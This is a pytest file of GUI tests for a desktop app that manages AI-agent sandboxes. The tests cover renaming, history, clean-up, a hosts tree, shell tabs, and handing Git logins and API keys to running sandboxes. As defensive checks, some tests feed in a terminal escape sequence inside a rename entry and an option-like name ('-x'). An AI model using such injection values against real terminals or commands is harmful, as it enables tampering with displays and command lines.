def test_rename_history_clean_up_and_untaint(window, monkeypatch, wait):
    page = window.sandboxes
    work = backend.Instance("session", "session:work", "work", session="work", state="running", run="claude-abc")
    monkeypatch.setattr(window.sai, "instances", lambda: ([work], []))
    ran = []
    monkeypatch.setattr(window.sai, "host_run", lambda name, *args, timeout=120: ran.append((name, args)) or (0, "ok", ""))
    monkeypatch.setattr(window.sai, "start_history", lambda name, host="local": [
        {"time": "2026-11-07T10:00:00Z", "event": "start", "run": "claude-abc", "agent": "claude"},
        {"time": "2026-11-07T11:00:00Z", "event": "rename", "run": "claude-abc", "to": "work\x1b[2J"}])
    collected, histories = [], ["gone"]

    def collect(host="local", dry_run=True, days=None):
        collected.append((host, dry_run, days))
        return {"removed": [{"name": "old", "agent": "codex", "last_used": "2026-08-01T10:00:00Z", "workspace": "/w"}],
                "leftovers": [], "histories": list(histories), "skipped": [], "damaged": [], "dry_run": dry_run,
                "days": 30}
    monkeypatch.setattr(window.sai, "collect", collect)
    read_now(page)
    page.table.selectRow(0)
    monkeypatch.setattr(QtWidgets.QInputDialog, "getText", lambda *a, **k: ("work-2", True))
    page.rename()
    assert wait(lambda: ("local", ("rename", "work", "work-2")) in ran, 15)
    # its outcome is shown once the background command is done (not later, over the history below)
    assert wait(lambda: any(title == "Rename work" for title, _, _ in widgets.SHOWN), 15)
    monkeypatch.setattr(QtWidgets.QInputDialog, "getText", lambda *a, **k: ("-x", True))
    count = len(ran)
    page.rename()
    assert len(ran) == count, "a name that reads as an option is refused"
    widgets.SHOWN.clear()
    page.history()
    assert wait(lambda: widgets.SHOWN, 15)
    title, text, _ = widgets.SHOWN[-1]
    assert title == "History of work" and "renamed to work\\x1b[2J" in text and "2026-11-07 10:00" in text
    monkeypatch.setattr(widgets, "AUTO_ANSWER", False)
    widgets.SHOWN.clear()
    page.clean_up()
    assert wait(lambda: widgets.SHOWN, 15) and "old" in widgets.SHOWN[-1][1] and "gone" in widgets.SHOWN[-1][1]
    assert collected == [("local", True, None)], "declined: only shown"
    monkeypatch.setattr(widgets, "AUTO_ANSWER", True)
    page.clean_up()
    # Removed with the --older-than of the list shown, after a dry run that still lists the same.
    assert wait(lambda: ("local", False, 30) in collected, 15) and ("local", True, 30) in collected
    # What would go changed between the list and the yes: nothing is removed, and it is said.
    real_collect_as_shown = window.sai.collect_as_shown

    def changing(host, shown):
        histories.append("new")
        return real_collect_as_shown(host, shown)
    monkeypatch.setattr(window.sai, "collect_as_shown", changing)
    collected.clear()
    widgets.SHOWN.clear()
    page.clean_up()
    assert wait(lambda: any("has changed" in text for _, text, _ in widgets.SHOWN), 15)
    assert ("local", False, 30) not in collected


def test_ended_starts_and_the_asking_marker(window, env, monkeypatch, wait):
    page = window.sandboxes
    run = fake_run(env)
    ended = backend.Instance("mcp", "ended:local:fetch", "fetch", mcp="fetch", state="stopped", host="local")
    monkeypatch.setattr(window.sai, "ended_starts", lambda name="local": [ended])
    read_now(page)
    rows = page.table.rowCount()
    page.show_ended.setChecked(True)
    assert wait(lambda: page.table.rowCount() == rows + 1, 15)
    page.table.selectRow(widgets.find_row(page.table, "ended:local:fetch"))
    assert not page.stop_button.isEnabled() and page.manage_buttons["history"].isEnabled()
    page.show_ended.setChecked(False)
    assert page.table.rowCount() == rows
    ask(run, "1700000000-1-1", kind="dns", name="pypi.org")
    window.approvals.poll()
    row = widgets.find_row(page.table, "run:claude-abc")
    assert row >= 0 and "asking" in page.table.item(row, 6).text()


def test_the_settings_are_in_the_menu_bar(window, monkeypatch):
    """A Settings menu of its own (Ctrl+,): the app's settings and the administrator's policy."""
    titles = [a.text() for a in window.menuBar().actions()]
    assert "&Settings" in titles and titles.index("&Settings") < titles.index("&Help")
    opened = []
    monkeypatch.setattr(window, "open_settings", lambda policy=False: opened.append(policy))
    window.actions["settings"].trigger()
    window.actions["policy"].trigger()
    assert opened == [False, True]
    assert "Ctrl+," in [s.toString() for s in window.actions["settings"].shortcuts()]


def test_the_sandboxes_tree_groups_each_hosts_starts_and_what_belongs_to_them(window, monkeypatch, wait):
    from sandbox_ai_app import start_tree
    page = sandboxes_tree(window, monkeypatch)
    assert wait(lambda: page.table.rowCount() == 4 and page.remote_reading is None, 15)
    tree = page.table
    # The hosts at the top: how many starts, how many run, whether they answer.
    tops = [tree.topLevelItem(i) for i in range(tree.topLevelItemCount())]
    assert [t.text(0) for t in tops] == ["This machine", "ct1", "ct2"]
    assert tops[1].text(1) == "Starts: 2, running: 2" and tops[1].text(6).startswith("answers")
    assert tops[2].text(1) == "Starts: 0, running: 0" and tops[2].text(6) == "no answer, not seen yet"
    assert "connection timed out" in tops[2].toolTip(0)
    # Only the starts are rows to act on (rowCount, item, find_row, row_key count them alone).
    assert [widgets.row_key(tree, r) for r in range(tree.rowCount())] == [
        "session:work", "mcp:fetch", backend.remote_key("ct1", "web"), backend.remote_key("ct1", "mcp-docs")]
    # Under a start: the MCP server it uses as a start row of its own (its buttons act on it), its helper, its pod.
    work = tree_item(page, "local", "session:work")
    assert children(work) == ["MCP server", "Helper", "Pod"]
    assert children(work, 1) == ["fetch", "helper-codex-1234abcd", "sandbox-work"]
    assert children(work, 6) == ["running", "not running", "running"]
    fetch = work.child(0)
    assert fetch.data(0, start_tree.KIND_ROLE) == "start" and fetch.data(0, start_tree.KEY_ROLE) == "mcp:fetch"
    assert "work uses it" in fetch.toolTip(0)
    assert "while it runs" in work.child(1).toolTip(0)
    # Under an MCP server: whom it serves besides the start it stands below (here: nobody).
    assert children(fetch) == []
    web = tree_item(page, "ct1", backend.remote_key("ct1", "web"))
    assert children(web, 1) == ["mcp-docs"] and children(web, 6) == ["running"], "mcp-docs is the server docs"
    assert web.child(0).data(0, start_tree.KIND_ROLE) == "start"
    # Local or remote on every row.
    assert {item.text(8) for item in tree.every_item()} == {"this machine", "ct1", "ct2"}
    assert all(item.text(8) == "ct1" for item in tree.every_item()
               if start_tree.id_host(item.data(0, start_tree.ID_ROLE)) == "ct1")


def test_the_rows_of_the_sandboxes_tree_that_are_not_starts_have_no_actions(window, monkeypatch, wait):
    page = sandboxes_tree(window, monkeypatch)
    assert wait(lambda: page.table.rowCount() == 4 and page.remote_reading is None, 15)
    buttons = [page.stop_button, *page.session_buttons.values(), *page.run_buttons, page.manage_buttons["rename"],
               page.manage_buttons["history"]]
    page.table.select_item(tree_item(page, "ct1"))
    assert page.current() is None and "ct1" in page.detail.text()
    assert not any(b.isEnabled() for b in buttons)
    assert all("A host's row" in b.toolTip() for b in [page.stop_button, *page.session_buttons.values()])
    pod = tree_item(page, "local", "session:work").child(2)
    page.table.select_item(pod)
    assert page.current() is None and not any(b.isEnabled() for b in buttons)
    assert "select the start itself" in page.stop_button.toolTip()
    # The start itself: its actions as ever.
    page.table.selectRow(widgets.find_row(page.table, "session:work"))
    assert page.current().key == "session:work"
    assert page.stop_button.isEnabled() and page.session_buttons["pause"].isEnabled()
    # The MCP server below a start is its own row, which stops.
    page.table.select_item(tree_item(page, "local", "session:work").child(0))
    assert page.current().key == "mcp:fetch" and page.stop_button.isEnabled()
    page.open_part(pod)  # stands for no row of its own: the selection stays
    assert page.current().key == "mcp:fetch"


def test_shell_opens_a_terminal_tab_with_sandbox_ai_shell_here_and_on_a_host(window, monkeypatch, wait):
    """Shell beside Attach: a new terminal tab (in the app) running `sandbox-ai shell NAME`, here or over SSH as
    attach goes there; a tab of its own each time. Only while the start runs."""
    page = sandboxes_tree(window, monkeypatch)
    assert wait(lambda: page.table.rowCount() == 4 and page.remote_reading is None, 15)
    opened = []
    monkeypatch.setattr(page, "terminal", lambda argv, title, embedded=None, **k: opened.append((argv, title, embedded)))
    monkeypatch.setattr(window.sai, "host_terminal", lambda name, *args: ["ssh", "-tt", name, "sandbox-ai", *args])
    shell = page.session_buttons["shell"]
    page.table.selectRow(widgets.find_row(page.table, "session:work"))
    assert shell.isEnabled() and widgets.button_text(shell) == i18n.tr("Shell") and "sandbox-ai shell NAME" in shell.toolTip()
    page.session("shell")
    page.session("shell")
    assert [argv[3:] for argv, _, _ in opened] == [["shell", "work"], ["shell", "work"]]
    assert opened[0][1] == i18n.tr("shell: {name}", name="work") and opened[0][2] is True
    page.table.selectRow(widgets.find_row(page.table, backend.remote_key("ct1", "web")))
    assert shell.isEnabled(), shell.toolTip()
    page.session("shell")
    assert opened[-1] == (["ssh", "-tt", "ct1", "sandbox-ai", "shell", "web"],
                          f"ct1: {i18n.tr('shell: {name}', name='web')}", True)
    # An MCP server's sandbox has none.
    page.table.selectRow(widgets.find_row(page.table, backend.remote_key("ct1", "mcp-docs")))
    assert not shell.isEnabled() and "MCP server" in shell.toolTip()


def test_the_sandboxes_tree_keeps_its_folds_and_selection_across_reads(window, monkeypatch, wait):
    page = sandboxes_tree(window, monkeypatch)
    assert wait(lambda: page.table.rowCount() == 4 and page.remote_reading is None, 15)
    work = tree_item(page, "local", "session:work")
    assert tree_item(page, "local").isExpanded() and not work.isExpanded(), "hosts open, starts closed at first"
    work.setExpanded(True)
    tree_item(page, "ct1").setExpanded(False)
    page.table.select_item(work.child(2))  # a part of a start: kept selected too
    read_now(page)
    page.refresh_remote()
    assert wait(lambda: page.remote_reading is None, 15)
    assert tree_item(page, "local", "session:work").isExpanded() and not tree_item(page, "ct1").isExpanded()
    selected = page.table.selected_item()
    assert selected is not None and selected.text(1) == "sandbox-work"
    # Kept for the next start, by host and start.
    groups = window.state.data["sandboxes-groups"]["open"]
    assert groups == {"local\nsession:work": True, "ct1\n": False}
    page.open_groups = {}
    page.load_groups(window.state)
    assert page.open_groups == groups
    # A start of another host selected: it stays selected through the next reads.
    page.table.selectRow(widgets.find_row(page.table, backend.remote_key("ct1", "web")))
    assert tree_item(page, "ct1").isExpanded(), "selecting a start opens its host"
    page.refresh_remote()
    assert wait(lambda: page.remote_reading is None, 15)
    read_now(page)
    assert page.current().key == backend.remote_key("ct1", "web")
    # View › Fold all / Unfold all act on the tree, and are kept.
    window.show_page("sandboxes")
    window.fold_all(True)
    read_now(page)
    tops = [page.table.topLevelItem(i) for i in range(page.table.topLevelItemCount())]
    assert not any(t.isExpanded() for t in tops) and window.state.data["sandboxes-groups"]["hosts"] is False
    window.fold_all(False)
    read_now(page)
    assert all(item.isExpanded() for item in page.table.every_item() if item.childCount())
    assert window.state.data["sandboxes-groups"] == {"open": {}, "hosts": True, "starts": True}
    assert page.current().key == backend.remote_key("ct1", "web")


def test_the_version_shows_at_the_bottom_right(window):
    from sandbox_ai_app import __version__
    label = window.findChild(QtWidgets.QLabel, "version_label")
    assert label is not None and label.isVisibleTo(window)
    assert __version__ in label.text() and label.toolTip()
    assert window.statusBar().layout() is not None



def test_the_version_says_where_the_app_runs_from_and_a_launcher_that_differs(window, monkeypatch):
    """After an update the running app may be older than the sandbox-ai it calls (2026-11-18: "it says 0.1.97"): the
    label says both versions then, its tooltip and Help > About the folder the app runs from."""
    from sandbox_ai_app import __version__
    label = window.findChild(QtWidgets.QLabel, "version_label")
    assert str(backend.PACKAGE_DIR) in label.toolTip() and str(window.sai.directory) in label.toolTip()
    monkeypatch.setattr(window.sai, "version", lambda: "9.9.9")
    other = window.make_version_label()
    assert other.text() == f"App {__version__} · sandbox-ai 9.9.9"
    other.deleteLater()
    monkeypatch.undo()
    monkeypatch.setattr(widgets, "AUTO_ANSWER", True)
    window.actions["about"].trigger()
    title, text, _ = widgets.SHOWN[-1]
    assert title == "About sandbox-ai-app" and f"sandbox-ai-app {__version__} from {backend.PACKAGE_DIR}" in text


def test_a_newer_start_gets_the_usual_quit(window, monkeypatch):
    """single_instance: a newer start asks the running app to make way - the window's own Quit (its questions); True
    when it quits or stops its work to quit, False when the human keeps the window."""
    monkeypatch.setattr(window, "quit_app", lambda: False)
    assert window.quit_for_another_start() is False
    monkeypatch.setattr(window, "stopping", True, raising=False)
    assert window.quit_for_another_start() is True
    monkeypatch.setattr(window, "stopping", False, raising=False)
    monkeypatch.setattr(window, "quit_app", lambda: True)
    assert window.quit_for_another_start() is True


def test_a_git_login_is_given_to_a_running_sandbox(window, env, wait, monkeypatch):
    """Credentials: a Git login given to a sandbox that runs (started before the login was added) - its row's menu or
    the button, a sandbox chosen, asked first, then `sandbox-ai git-logins give RUN URL --secret SECRET --user USER`
    (--keep: for its project's later starts too; the older form was net allow --git-token-secret). The message names
    the run id and the start's name."""
    from sandbox_ai_app import credentials_page as C
    from sandbox_ai_app.backend import Instance
    page = window.credentials
    box = next(b for b in page.findChildren(C.GitLoginsBox))
    box.entries = [{"url": "https://git.example", "user": "me", "secret": "GIT_TOKEN"}]
    widgets.fill(box.list, [box.row(e) for e in box.entries])
    box.list.selectRow(0)
    assert C.git_login_url(box.entries[0]) == "https://me@git.example"
    running = Instance("run", "run:claude-1", "brisk-otter", run="claude-1", agent="claude", state="running")
    stopped = Instance("session", "session:old", "old", run=None, state="stopped")
    monkeypatch.setattr(window.sai, "instances", lambda: ([running, stopped], []))
    sent = []
    monkeypatch.setattr(window.sai, "host_run", lambda host, *args, timeout=None: sent.append((host, *args)) or (0, "", ""))
    monkeypatch.setattr(C.GiveDialog, "exec", lambda self: (self.keep.setChecked(True), QtWidgets.QDialog.DialogCode.Accepted)[1])
    box.give()
    assert wait(lambda: sent, 10)
    assert sent[-1] == ("local", "git-logins", "give", "--secret", "GIT_TOKEN", "--user", "me", "--keep", "--",
                        "claude-1", "https://git.example")
    assert wait(lambda: "claude-1 (brisk-otter) has the Git login for https://git.example (user me) now"
                in box.message.text(), 10)
    # (the pointer is a button since fcc7acb3e: Show its network… beside the line, no command to copy)
    assert "sandbox-ai net show" not in box.message.text()
    assert box.message.label.fix_entry()[0] == "Show its network…"
    box.entries[0]["secret"] = ""
    box.give()
    assert "names no secret" in box.message.text()


def test_a_secret_is_given_to_a_running_sandbox_as_an_api_key(window, env, wait, monkeypatch):
    """Credentials, Secrets: a secret given to a sandbox that runs as an API key - its row's menu or the button, the
    sandbox, the server and the variable chosen, asked first, then `sandbox-ai secrets give RUN SECRET --api-key HOST
    --as NAME` (the older form was net allow --api-key HOST=NAME=SECRET). The key stays with the sandbox's proxy; the
    message names the run id and the start's name and says the placeholder line."""
    from sandbox_ai_app import credentials_page as C
    from sandbox_ai_app.backend import Instance
    page = window.credentials
    widgets.fill(page.secrets, [["OPENROUTER", "keyring", ""]])
    page.secrets.selectRow(0)
    running = Instance("run", "run:claude-1", "brisk-otter", run="claude-1", agent="claude", state="running")
    monkeypatch.setattr(window.sai, "instances", lambda: ([running], []))
    sent = []
    monkeypatch.setattr(window.sai, "host_run", lambda host, *args, timeout=None: sent.append((host, *args)) or (0, "", ""))
    typed = {"host": "OpenRouter.ai", "variable": "OPENROUTER_API_KEY"}

    def accept(dialog):
        dialog.host.setText(typed["host"])
        dialog.variable.setText(typed["variable"])
        assert dialog.problem() is None
        return QtWidgets.QDialog.DialogCode.Accepted
    monkeypatch.setattr(C.GiveDialog, "exec", accept)
    page.give_secret()
    assert wait(lambda: sent, 10)
    assert sent[-1] == ("local", "secrets", "give", "claude-1", "OPENROUTER", "--api-key", "openrouter.ai", "--as",
                        "OPENROUTER_API_KEY")
    assert wait(lambda: "claude-1 (brisk-otter) has the key OPENROUTER_API_KEY now, for HTTPS requests to "
                "openrouter.ai only: in the sandbox, export "
                "OPENROUTER_API_KEY=sandbox-ai-api-key-placeholder-OPENROUTER_API_KEY" in page.message.text(), 10)
    # What the dialog refuses: an address or URL as the server, a variable that is no name.
    dialog = C.GiveDialog(page, [running], secret="OPENROUTER")
    assert dialog.variable.text() == "OPENROUTER"
    for host, variable in (("https://openrouter.ai", "K"), ("192.0.2.1", "K"), ("openrouter.ai", "1K")):
        dialog.host.setText(host)
        dialog.variable.setText(variable)
        assert dialog.problem()
    dialog.deleteLater()
    page.secrets.clearSelection()
    page.give_secret()
    assert "Choose a secret in the list first" in page.message.text()


def test_a_secret_given_to_a_git_servers_host_is_offered_as_a_git_login(window, env, wait, monkeypatch):
    """A secret given to github.com (a forge) or to a configured Git login's server is offered explicitly as a Git
    login (for git push), chosen first - never silently made an API key; the API key stays one click away. The login
    goes out as `sandbox-ai git-logins give RUN https://HOST --secret NAME --user USER`."""
    from sandbox_ai_app import credentials_page as C
    from sandbox_ai_app.backend import Instance
    page = window.credentials
    page.state["git"] = [{"url": "https://git.example.org", "user": "me", "secret": "GITEA"}]
    assert {"github.com", "gitlab.com", "git.example.org"} <= page.git_hosts()
    running = Instance("run", "run:claude-1", "brisk-otter", run="claude-1", agent="claude", state="running")
    dialog = C.GiveDialog(page, [running], secret="GH_PUSH", git_hosts=page.git_hosts())
    dialog.show()
    dialog.host.setText("api.example.com")
    # (the choice of a key or a variable is there for every host; a Git login only for a Git server's)
    assert dialog.kinds.isVisibleTo(dialog) and not dialog.as_login.isVisibleTo(dialog)
    assert not dialog.as_git_login() and dialog.variable.isVisibleTo(dialog)
    dialog.host.setText("GitHub.com")
    assert dialog.kinds.isVisibleTo(dialog) and dialog.as_git_login() and dialog.user.isVisibleTo(dialog)
    assert not dialog.variable.isVisibleTo(dialog) and dialog.problem() is None
    dialog.as_key.setChecked(True)  # the API key, chosen by hand, stays chosen
    dialog.host.setText("gitlab.com")
    assert not dialog.as_git_login() and dialog.variable.isVisibleTo(dialog)
    dialog.close()
    dialog.deleteLater()
    widgets.fill(page.secrets, [["GH_PUSH", "keyring", ""]])
    page.secrets.selectRow(0)
    monkeypatch.setattr(window.sai, "instances", lambda: ([running], []))
    sent = []
    monkeypatch.setattr(window.sai, "host_run", lambda host, *args, timeout=None: sent.append((host, *args)) or (0, "", ""))

    def accept(dialog):
        dialog.host.setText("git.example.org")
        dialog.user.setText("me")
        assert dialog.as_git_login()
        return QtWidgets.QDialog.DialogCode.Accepted
    monkeypatch.setattr(C.GiveDialog, "exec", accept)
    page.give_secret()
    assert wait(lambda: sent, 10)
    assert sent[-1] == ("local", "git-logins", "give", "--secret", "GH_PUSH", "--user", "me", "--", "claude-1",
                        "https://git.example.org")
    assert wait(lambda: "claude-1 (brisk-otter) has the Git login for https://git.example.org (user me) now"
                in page.message.text(), 10)


def test_notifications_are_off_by_default_and_go_to_the_log(window, monkeypatch):
    """The setting notifications is off by default: nothing pops up, the notification is logged with its level,
    and the app still tells the launchers that it shows the questions (they wait on the Approvals page)."""
    from sandbox_ai_app import applog
    assert backend.SETTINGS["notifications"] is False
    logged = []
    monkeypatch.setattr(applog, "log", lambda level, area, text, *a, **k: logged.append((level, area, text)))
    before = len(window.notifier.toasts)
    window.sai.save_setting("notifications", False)
    assert window.notify("sandbox-ai asks: x", "y", level="error") is None
    assert len(window.notifier.toasts) == before
    assert ("ERROR", "notifications", "sandbox-ai asks: x: y") in logged
    window.sai.save_setting("notifications", True)
    try:
        assert window.notify("t", "u", level="info") is not None
    finally:
        window.sai.save_setting("notifications", False)
